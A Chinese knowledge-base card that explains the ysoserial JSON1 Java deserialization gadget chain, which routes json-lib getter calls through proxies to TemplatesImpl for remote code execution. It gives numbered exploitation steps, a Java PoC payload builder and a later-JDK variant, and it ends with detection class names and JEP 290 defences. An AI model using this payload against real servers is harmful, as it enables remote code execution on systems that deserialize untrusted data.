---
id: web-java-deser-yso-json1-compositeinvocationhandler-jdkdynamicaopproxy
title: ysoserial JSON1 动态代理链：CompositeInvocationHandlerImpl 按声明类分流，AnnotationInvocationHandler 预置 getCompositeType 返回、JdkDynamicAopProxy 反射 TemplatesImpl
type: scenario
domain: web
path: web/java/deserialization
technique: json1-composite-invocation-handler-dynamic-proxy-templatesimpl
tags:
- java
- deserialization
- json-lib
- spring-aop
- dynamic-proxy
- invocationhandler
- templatesimpl
- ysoserial
affected_versions: JSON1 原始形态适用于 JDK 8u71-b12 之前；8u71-b12 起 AnnotationInvocationHandler 无法代理非注解接口，需改用 JdkDynamicAopProxy + CompositeDataSupport 代理方案
severity: critical
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1084
  verified_at: '2026-12-12T17:47:30+08:00'
  notes: 已对照原文与全部12张图片核对：调用栈、makeCallerChain结构、CompositeInvocationHandlerImpl分流、AnnotationInvocationHandler预置getCompositeType、JdkDynamicAopProxy反射TemplatesImpl均一致；affected_versions的jdk8u71-b12边界与原文明确表述一致（原文未给json-lib/spring版本，未额外填写）；原文未实际执行验证，confidence medium成立
url: /docs/web/java/deserialization/web-java-deser-yso-json1-compositeinvocationhandler-jdkdynamicaopproxy/
draft: false
kb_aliases:
- JSON1 链
- ysoserial JSON1
- CompositeInvocationHandlerImpl 分流
- JdkDynamicAopProxy 反序列化
- AnnotationInvocationHandler getCompositeType
- json-lib TabularDataSupport 链
- JDK 8u71 JSON1 绕过
---

# 一句话结论

ysoserial JSON1 链利用 `HashMap.readObject` 触发 `TabularDataSupport.equals` → `containsValue` → `net.sf.json.JSONObject` 遍历 getter 的路径，让一个同时实现 `CompositeData` 与 `Templates` 的 JDK 动态代理被逐个调用；代理的 `CompositeInvocationHandlerImpl` 按 `method.getDeclaringClass()` 分流：`CompositeData` 的方法交给 `AnnotationInvocationHandler` 从预置 Map 返回一个 `CompositeType` 实例（避免 `getCompositeType` 抛异常中断链），其余接口方法交给默认 `JdkDynamicAopProxy` 反射调用其 target——恶意的 `TemplatesImpl.getOutputProperties()`，最终触发 `newTransformer` 的类加载 RCE。JDK 8u71-b12 之后 `AnnotationInvocationHandler` 不能再代理非注解接口，需用 `JdkDynamicAopProxy` 代理 JDK 自带的 `CompositeDataSupport` 来实现同样的“返回无害值”效果。

# 原理

- **入口与触发**：`Gadgets.makeMap(t1, t2)` 生成以两个 `TabularDataSupport` 为键的 HashMap；反序列化 `HashMap.readObject` 逐个 put 时，两个键哈希相同进入 `equals` 比较，`TabularDataSupport.equals` 对另一个表调用 `containsValue(CompositeData)`，遍历其 `dataMap` 中的 `JSONObject` 值。
- **getter 遍历**：json-lib 的 `JSONObject.containsValue` 在 `_processValue` 里对 JavaBean 走 `PropertyUtils.getProperty`，会调用对象上所有 public getter——因此需要让后续节点实现 `CompositeData` 接口（`containsValue` 参数类型要求），同时代理对象上还挂了 `Templates` 接口，使 `getOutputProperties` 也被枚举到。
- **CompositeInvocationHandlerImpl 的分流**：`invoke` 中取 `method.getDeclaringClass()`，先查 `classToInvocationHandler`；命中则交给对应 handler，否则交给 `defaultHandler`。构造时把 `CompositeData.class` 映射到“预置返回值的 handler”，把默认 handler 设为 Spring AOP 的 `JdkDynamicAopProxy`——这样同一个代理面对不同接口的方法会走不同逻辑。
- **AnnotationInvocationHandler 预置返回值**：其 `invoke` 的 default 分支从 `memberValues` 中按方法名取值返回（取不到才抛 `IncompleteAnnotationException`）。把 `{getCompositeType: CompositeType实例}` 放进 Map，`getCompositeType` 就返回一个合法 `CompositeType`，避免 json-lib 遍历在这里因异常中断——文章把它形容为“垃圾桶”，价值不在返回值本身，而在让链继续。
- **JdkDynamicAopProxy 反射调用**：`JdkDynamicAopProxy.invoke` 从 `advised.targetSource` 取 target（`SingletonTargetSource` 持有恶意 `TemplatesImpl`），无拦截器时走 `AopUtils.invokeJoinpointUsingReflection(target, method, args)`，即 `method.invoke(TemplatesImpl, args)`；于是 `Templates#getOutputProperties` 落到 `TemplatesImpl.getOutputProperties → newTransformer`，进而 `getTransletInstance → defineTransletClasses → defineClass` 加载攻击者字节码，static 块执行命令。
- **JDK 8u71-b12 的变化**：该版本起 `AnnotationInvocationHandler` 只接受注解接口的方法（方法名必须是注解成员），无法再代理 `CompositeData` 的 `getCompositeType`，调用会抛异常导致链断。文章的替代方案是再建一个 `JdkDynamicAopProxy` 来代理 `CompositeData` 接口（要求 target 同时实现 `Serializable`），并选用 JDK 自带的 `javax.management.openmbean.CompositeDataSupport` 作为 target；`getCompositeType` 被反射调用后返回无害值（null），仍由 `CompositeInvocationHandlerImpl` 的分流保住链的继续执行。
- **成立根源**：JDK 动态代理把“接口方法调用”变成对 `InvocationHandler.invoke` 的间接调用；攻击者因此可以在反序列化这种“只能控制对象图、不能控制代码”的场景里，用代理把任意 getter 调用重定向到反射调用目标对象，并用多层 handler 分别解决“调用哪个方法”“返回什么值避免报错”两个问题。

# 触发条件

- 反序列化入口可被攻击者控制（原生 `ObjectInputStream`）。
- classpath 存在 json-lib（`net.sf.json.JSONObject`/`TabularDataSupport`）与 spring-aop（`JdkDynamicAopProxy`、`AdvisedSupport`）；sink 依赖 JDK 自带 `TemplatesImpl`。
- 原始 JSON1 形态要求 JDK 8u71-b12 之前；更高版本需要 `CompositeDataSupport` 代理变体，且目标环境可序列化相应的 `JdkDynamicAopProxy`/`AdvisedSupport` 图。
- 无 JEP 290 过滤器/黑名单拦截 `CompositeInvocationHandlerImpl`、`JdkDynamicAopProxy`、`AnnotationInvocationHandler`、`TemplatesImpl` 等类。

# 利用步骤

1. 用 `Gadgets.createTemplatesImpl(command)` 生成恶意 `TemplatesImpl`（`_bytecodes` 为继承 `AbstractTranslet` 的类，static 块放命令）。
2. `new AdvisedSupport()`，`setTarget(templatesImpl)`；用 `JdkDynamicAopProxy` 包成默认 handler（负责真正的反射调用）。
3. 构造 `CompositeType` 实例（任意合法内容均可，只为让 `getCompositeType` 返回非异常值）；`Gadgets.createMemoizedInvocationHandler(map("getCompositeType", compositeType))` 得到 `AnnotationInvocationHandler`。
4. 反射实例化 `com.sun.corba.se.spi.orbutil.proxy.CompositeInvocationHandlerImpl`，把 `CompositeData.class → cdsHandler` 放进 `classToInvocationHandler`，`defaultHandler` 设为第 2 步的 AOP handler。
5. `Proxy.newProxyInstance(..., new Class[]{CompositeData.class, Templates.class}, compositeHandler)` 生成双接口代理。
6. 把代理放进 json-lib `JSONObject` 的 `properties` Map（键 `t`），再分别反射设置到两个 `TabularDataSupport` 的 `dataMap`；两个表使用相同的 `TabularType` 以保证 `equals` 走到 `containsValue`。
7. 用 `Gadgets.makeMap(t1, t2)` 生成 HashMap 并序列化；目标反序列化时按上述调用链触发 `TemplatesImpl.newTransformer`。
8. JDK 8u71-b12 及以上：把第 3 步的 `AnnotationInvocationHandler` 换成“以 `CompositeDataSupport` 为 target 的 `JdkDynamicAopProxy`”，其余结构不变（该变体文章未给出完整 PoC）。

# PoC

以下为原文 `makeCallerChain` 的核心结构（省略工具函数实现，`TemplatesImpl` 构造同 ysoserial）：

```java
CompositeType rt = new CompositeType("a", "b", new String[]{"a"},
        new String[]{"a"}, new OpenType[]{SimpleType.INTEGER});
TabularType tt = new TabularType("a", "b", rt, new String[]{"a"});
TabularDataSupport t1 = new TabularDataSupport(tt);
TabularDataSupport t2 = new TabularDataSupport(tt);

AdvisedSupport as = new AdvisedSupport();
as.setTarget(Gadgets.createTemplatesImpl(command));
InvocationHandler aop = (InvocationHandler) Reflections.newInstance(
        "org.springframework.aop.framework.JdkDynamicAopProxy", as);

InvocationHandler cds = Gadgets.createMemoizedInvocationHandler(
        Gadgets.createMap("getCompositeType", rt));   // AnnotationInvocationHandler

InvocationHandler ch = (InvocationHandler) Reflections.newInstance(
        "com.sun.corba.se.spi.orbutil.proxy.CompositeInvocationHandlerImpl");
((Map) Reflections.getFieldValue(ch, "classToInvocationHandler"))
        .put(CompositeData.class, cds);
Reflections.setFieldValue(ch, "defaultHandler", aop);

CompositeData proxy = (CompositeData) Gadgets.createProxy(ch,
        CompositeData.class, Templates.class);

JSONObject jo = new JSONObject();
Reflections.setFieldValue(jo, "properties", Gadgets.createMap("t", proxy));
Reflections.setFieldValue(t1, "dataMap", jo);
Reflections.setFieldValue(t2, "dataMap", jo);
return Gadgets.makeMap(t1, t2);
```

说明：原文未实际弹计算器验证 JSON1（仅给出 ysoserial 源码与流程注解），本卡按源码结构整理，未执行。

# 变体与关联

- **JDK 8u71-b12+ 变体**：`CompositeData` 的 handler 从 `AnnotationInvocationHandler` 换成 `JdkDynamicAopProxy`，target 选 `javax.management.openmbean.CompositeDataSupport`（实现 `Serializable`），`getCompositeType` 反射返回无害值（null），链其余部分不变。
- **Spring1/Spring2 链**：同样依赖 `AnnotationInvocationHandler` 返回定制对象 + `ObjectFactoryDelegatingInvocationHandler`/`JdkDynamicAopProxy` 反射调用 `TemplatesImpl`，但入口是 `MethodInvokeTypeProvider.readObject`（见 [[web-java-deser-yso-spring1-spring2-methodinvoketypeprovider-templatesimpl]]）；本卡的区别是入口为 json-lib 的 getter 遍历，并用 `CompositeInvocationHandlerImpl` 做多接口分流。
- **同类代理技巧**：`CompositeInvocationHandlerImpl` 也可用于让任意 payload 伪装成 `CompositeData` 以满足上游接口约束；`AnnotationInvocationHandler` 的“按方法名返回预置值”可用于修补链上会抛异常的 getter；`JdkDynamicAopProxy` 的 target 可换成任意带危险 getter 的对象。
- **边界**：依赖 spring-aop 的 `JdkDynamicAopProxy` 可序列化图、json-lib 的 `JSONObject/TabularDataSupport` 实现细节；高版本 JDK 需变体；JEP 290 过滤器/黑名单可直接拦截。

# 检测与防御

- 检测：反序列化流量/字节流中出现 `com.sun.corba.se.spi.orbutil.proxy.CompositeInvocationHandlerImpl`、`org.springframework.aop.framework.JdkDynamicAopProxy`、`sun.reflect.annotation.AnnotationInvocationHandler`、`net.sf.json.JSONObject`、`javax.management.openmbean.TabularDataSupport`、`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 等类名；运行时监控 `Proxy.newProxyInstance` 与 `InvocationHandler.invoke` 异常频繁、`TemplatesImpl.defineClass` 调用。
- 防御：对不可信数据启用 JEP 290 `ObjectInputFilter`（按类白名单）并禁止 `TemplatesImpl`、`JdkDynamicAopProxy`、`CompositeInvocationHandlerImpl` 等 gadget 类；升级 JDK 只能消除原始形态、不能消除变体，需配合黑名单/RASP；避免在反序列化路径上使用 json-lib 处理不可信对象；对第三方组件做 SCA，移除不必要的 json-lib/spring-aop 旧版本。
